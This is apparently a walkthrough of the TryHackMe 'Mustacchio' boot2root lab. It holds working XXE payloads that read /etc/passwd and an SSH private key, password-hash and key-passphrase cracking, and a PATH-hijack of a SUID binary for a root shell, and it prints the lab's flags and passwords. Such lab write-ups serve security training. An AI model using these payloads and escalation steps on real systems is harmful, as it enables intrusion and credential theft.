# Mustacchio

## Information

- Lab: [Mustacchio](https://tryhackme.com/room/mustacchio)
- Category: Boot2Root
- Difficulty: Easy
- Description:
```text
Easy boot2root machine
```

## Kill Chain

1. Scan all ports with `rustscan` → find port 22 (SSH), 80 (Apache), 8765 (nginx - Admin Panel).
2. Scan hidden directories on port 80 with `dirsearch` → find `/custom/js/users.bak`.
3. Extract the SQLite database from `users.bak` → get the `admin` username and its password hash.
4. Crack the hash with CrackStation → get the password `bulldog19`.
5. Log in to the Admin Panel (port 8765) with `admin:bulldog19`.
6. Find a comment feature that takes XML input; view the page source and find the endpoint `/auth/dontforget.bak` and a hint about the SSH user `barry`.
7. Get a sample XML structure from `dontforget.bak`, then exploit an XXE vulnerability to read system files (`/etc/passwd`, `/home/barry/.ssh/id_rsa`).
8. Crack the private key's passphrase with `ssh2john` + `john` (rockyou wordlist) → get `urieljames`.
9. SSH into the server as `barry` → read `user.txt`.
10. Look for SUID files (`find / -perm -4000`) → find `/home/joe/live_log`, which calls `tail` using a relative path.
11. Exploit PATH hijacking: create a fake `tail` file that runs `bash`, change the `$PATH` variable, then run `live_log` → get a root shell.
12. Read `root.txt` → lab complete.

## Solution

First, I'll scan which ports are open on the target IP using rustscan

```sh
rustscan -a <MACHINE_IP> -r 1-65535 -- -sC -sV
```

```txt
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 62 OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 58:1b:0c:0f:fa:cf:05:be:4c:c0:7a:f1:f1:88:61:1c (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC2WTNk2XxeSH8TaknfbKriHmaAOjRnNrbq1/zkFU46DlQRZmmrUP0uXzX6o6mfrAoB5BgoFmQQMackU8IWRHxF9YABxn0vKGhCkTLquVvGtRNJjR8u3BUdJ/wW/HFBIQKfYcM+9agllshikS1j2wn28SeovZJ807kc49MVmCx3m1OyL3sJhouWCy8IKYL38LzOyRd8GEEuj6QiC+y3WCX2Zu7lKxC2AQ7lgHPBtxpAgKY+txdCCEN1bfemgZqQvWBhAQ1qRyZ1H+jr0bs3eCjTuybZTsa8aAJHV9JAWWEYFegsdFPL7n4FRMNz5Qg0BVK2HGIDre343MutQXalAx5P
|   256 3c:fc:e8:a3:7e:03:9a:30:2c:77:e0:0a:1c:e4:52:e6 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBCEPDv6sOBVGEIgy/qtZRm+nk+qjGEiWPaK/TF3QBS4iLniYOJpvIGWagvcnvUvODJ0ToNWNb+rfx6FnpNPyOA0=
|   256 9d:59:c6:c7:79:c5:54:c4:1d:aa:e4:d1:84:71:01:92 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGldKE9PtIBaggRavyOW10GTbDFCLUZrB14DN4/2VgyL
80/tcp   open  http    syn-ack ttl 62 Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Mustacchio | Home
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.18 (Ubuntu)
| http-robots.txt: 1 disallowed entry 
|_/
8765/tcp open  http    syn-ack ttl 62 nginx 1.10.3 (Ubuntu)
|_http-title: Mustacchio | Login
| http-methods: 
|_  Supported Methods: GET HEAD POST
|_http-server-header: nginx/1.10.3 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

So the target host has these open ports:
- 22: running an SSH service
- 80: running an HTTP service with Apache
- 8765: running an HTTP service with nginx

I open:

```txt
http://10.49.171.212:80
```

![alt text](images/image.png)

It looks like a simple personal/business website with a minimal design.

I'll check for hidden directories:

```sh
dirsearch -u http://<MACHINE_IP>/
```

```txt
[21:11:43] 200 -    3KB - /about.html
[21:12:00] 200 -    1KB - /contact.html
[21:12:01] 200 -    1KB - /custom/
[21:12:05] 301 -   314B - /fonts  ->  http://10.49.171.212/fonts/
[21:12:06] 200 -    2KB - /gallery.html
[21:12:08] 301 -   315B - /images  ->  http://10.49.171.212/images/
[21:12:08] 200 -    6KB - /images/
[21:12:08] 200 -    2KB - /index.html
[21:12:15] 400 -   301B - /Office/graph.php#xxe
[21:12:21] 200 -    28B - /robots.txt
```

One directory in the list catches my attention: `/custom`

I open:

```txt
http://<MACHINE_IP>/custom
```

![alt text](images/image-1.png)

I go further into `js/`:

![alt text](images/image-2.png)

I download the file `users.bak` and read its content:

```txt
strings users.bak
```

```txt
SQLite format 3
tableusersusers
CREATE TABLE users(username text NOT NULL, password text NOT NULL)
]admin1868e36a6d2b17d4c2745f1659433a54d4bc5f4b
```

This is valuable info about the admin's login account: the username `admin` and the password hash `1868e36a6d2b17d4c2745f1659433a54d4bc5f4b`

I use [CrackStation](https://crackstation.net/) to crack this hash:

![alt text](images/image-3.png)

And I get the admin's password:

```txt
bulldog19
```

But on the current website, I can't find any login form, so I check one more thing:

```txt
http://<MACHINE_IP>:8765
```

That's exactly what I was looking for — the `Admin Panel` login form

![alt text](images/image-4.png)

I log in with the credentials:

```txt
admin:bulldog19
```

![alt text](images/image-5.png)

Inside the panel there's one main feature: `Add a comment on a website`. I try entering a harmless payload and submit it

![alt text](images/image-6.png)

I get back three empty fields: `Name`, `Author`, and `Comment`. I try leaving everything blank and press submit

![alt text](images/image-7.png)

```txt
Insert XML Code!
```

So now I know the content entered in the form is XML code. Instead of guessing the tag names, I'll do a bit more recon on the website.

I try viewing the page source:

![alt text](images/image-8.png)

There are two very valuable clues here: first, there might be an endpoint `/auth/dontforget.bak`; second, I might be able to SSH into the server with the username `barry` and his key.

I try to access:

```txt
http://<MACHINE_IP>/auth/dontforget.bak
```

And I get:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<comment>
  <name>Joe Hamd</name>
  <author>Barry Clad</author>
  <com>his paragraph was a waste of time and space. If you had not read this and I had not typed this you and I couldâ€™ve done something more productive than reading this mindlessly and carelessly as if you did not have anything else to do in life. Life is so precious because it is short and you are being so careless that you do not realize it until now since this void paragraph mentions that you are doing something so mindless, so stupid, so careless that you realize that you are not using your time wisely. You couldâ€™ve been playing with your dog, or eating your cat, but no. You want to read this barren paragraph and expect something marvelous and terrific at the end. But since you still do not realize that you are wasting precious time, you still continue to read the null paragraph. If you had not noticed, you have wasted an estimated time of 20 seconds.</com>
</comment>
```

Now I know the XML structure and the tag names to fill in the original form! It looks like this:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<comment>
  <name>Name</name>
  <author>Author name</author>
  <com>Comment</com>
</comment>
```

Back at the original form, I try entering:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<comment>
  <name>Test</name>
  <author>Carax49</author>
  <com>Ahihi</com>
</comment>
```

And it works!

![alt text](images/image-9.png)

From here I can abuse the `XXE` vulnerability to read files on the server, and with it read `barry`'s `id_rsa` file to get his SSH key

First I try reading `/etc/passwd` with this payload:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY ext SYSTEM "file:///etc/passwd" > ]>
<comment>
  <name>Test</name>
  <author>Carax49</author>
  <com>&ext;</com>
</comment>
```

And it works — the content of `/etc/passwd` shows up in the `Comment` field

![alt text](images/image-10.png)

And to read Barry's SSH key, I just need this payload:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY ext SYSTEM "file:///home/barry/.ssh/id_rsa" > ]>
<comment>
  <name>Test</name>
  <author>Carax49</author>
  <com>&ext;</com>
</comment>
```

![alt text](images/image-11.png)

Now I have Barry's SSH private key, but it looks encrypted, so I'll crack it with `John the Ripper`.

First, I copy the key content and save it to a file named `id_rsa`

Then I set the permissions of `id_rsa` to `600`

```sh
chmod 600 id_rsa
```

I convert it into a hash format that `John the Ripper` can read

```sh
ssh2john id_rsa > id_rsa.hash
```

And use `John the Ripper` to crack the password with the `rockyou` wordlist

```sh
john id_rsa.hash -w=/usr/share/wordlists/rockyou.txt
```

```txt
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [MD5/bcrypt-pbkdf/[3]DES/AES 32/64])
Cost 1 (KDF/cipher [0:MD5/AES 1:MD5/[3]DES 2:bcrypt-pbkdf/AES]) is 0 for all loaded hashes
Cost 2 (iteration count) is 1 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
urieljames       (id_rsa)     
1g 0:00:00:00 DONE (2026-12-31 22:12) 3.030g/s 9003Kp/s 9003Kc/s 9003KC/s urielmiguel..urielito24
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

I check the result with:

```sh
john --show id_rsa.hash
```

```txt
id_rsa:urieljames

1 password hash cracked, 0 left
```

So now I have the key's passphrase: `urieljames`

With this info, I'll SSH into the server using Barry's account

```sh
ssh barry@10.49.171.212 -i id_rsa
```

I enter the passphrase `urieljames` when asked, and the SSH login works

![alt text](images/image-12.png)

The first flag is right in barry's `/home` folder:

```sh
barry@mustacchio:~$ cat ~/user.txt 
62d77a4d5f97d47c5aa38b3b2651b831
```

So I have the answer to the question:

```txt
What is the user flag?
```

*Answer: 62d77a4d5f97d47c5aa38b3b2651b831*

Next is finding the root flag. It's in the `/root` folder, and user `barry` doesn't have permission to read it, so I need to escalate privileges.

I quickly check `sudo -l` and `ps aux`, but find nothing useful. So I look for files with the SUID bit:

```sh
find / -type f -perm -4000 2>/dev/null
```

```txt
/usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
/usr/lib/eject/dmcrypt-get-device
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/snapd/snap-confine
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/bin/passwd
/usr/bin/pkexec
/usr/bin/chfn
/usr/bin/newgrp
/usr/bin/at
/usr/bin/chsh
/usr/bin/newgidmap
/usr/bin/sudo
/usr/bin/newuidmap
/usr/bin/gpasswd
/home/joe/live_log
/bin/ping
/bin/ping6
/bin/umount
/bin/mount
/bin/fusermount
/bin/su
```

Everything looks normal except:

```txt
/home/joe/live_log
```

I check quickly:

```sh
barry@mustacchio:~$ ls -l /home/joe/live_log
-rwsr-xr-x 1 root root 16832 Jun 12  2021 /home/joe/live_log
```

So I confirm `/home/joe/live_log` has the SUID bit and is owned by `root`, which means I can run this file as `root`.

I check the content inside the file:

```sh
strings /home/joe/live_log
```

```txt
/lib64/ld-linux-x86-64.so.2
libc.so.6
setuid
printf
system
__cxa_finalize
setgid
__libc_start_main
GLIBC_2.2.5
_ITM_deregisterTMCloneTable
__gmon_start__
_ITM_registerTMCloneTable
u+UH
[]A\A]A^A_
Live Nginx Log Reader
tail -f /var/log/nginx/access.log

...
```

I notice the line `tail -f /var/log/nginx/access.log`. So this file prints out the access log of the nginx service running on the server.

The command this file runs is `tail`, which means that `tail` command is run as `root`

But I notice that the program runs `tail` without using an absolute path (e.g. `/usr/bin/tail`)

Normally, when a command is called by a relative path, the system looks for the executable file in the order listed in `$PATH` and runs the first one it finds.

This can lead to a `Path Hijacking` vulnerability. To exploit this, I will:

Create a fake executable file named `tail`, with the content `id`, in the `/home/barry` directory, then give it execute permission with `chmod +x`:

```sh
echo "id" > /home/barry/tail && chmod +x /home/barry/tail
```

Next, I'll change the `$PATH` variable, adding `/home/barry` to the front so the `tail` command gets looked up in `/home/barry` first:

```sh
export PATH=/home/barry:$PATH
```

And run the `tail` command:

![alt text](images/image-13.png)

And it works! Instead of printing the last lines of the given file, `tail` now runs the `id` command.

Next, I change the content of the fake `tail` file to `bash`:

```sh
echo "bash" > /home/barry/tail
```

And run `/home/joe/live_log` so the fake tail file gets executed as `root`:

![alt text](images/image-14.png)

And I've successfully gotten a root shell! All that's left is to read the root flag in `/root/root.txt`

```sh
root@mustacchio:~# cat /root/root.txt 
3223581420d906c4dd1a5f9b530393a5
```

and answer the question:

```txt
What is the root flag?
```

*Answer: 3223581420d906c4dd1a5f9b530393a5*

Lab solved successfully!